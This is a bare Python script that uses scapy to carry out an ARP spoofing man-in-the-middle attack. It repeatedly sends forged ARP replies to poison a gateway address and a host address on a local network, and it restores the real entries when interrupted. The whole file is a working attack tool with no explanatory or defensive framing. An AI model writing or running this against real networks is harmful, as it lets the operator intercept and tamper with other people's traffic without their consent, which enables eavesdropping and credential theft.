#!/usr/lib/python

import scapy.all as scapy
import time

def restore(destination_ip, source_ip):
    target_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    packet = scapy.ARP(op=2, pdst=destination_ip, hwdst=target_mac, psrc=source_ip, hwsrc=source_mac)
    scapy.send(packet, verbose=False)


def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast/arp_request

    answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=False)[0]
    if len(answered_list) == 0:
        return None

    return answered_list[0][1].hwsrc


def spoof_arp(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.send(packet, verbose=False)


def main():
    try:
        while True:
            spoof_arp("192.168.1.254", "192.168.1.13")
            spoof_arp("192.168.1.13", "192.168.1.254")
            time.sleep(2)

    except KeyboardInterrupt:
            restore("192.168.1.254", "192.168.1.13")
            restore("192.168.1.13", "192.168.1.254")
            exit(0)



main()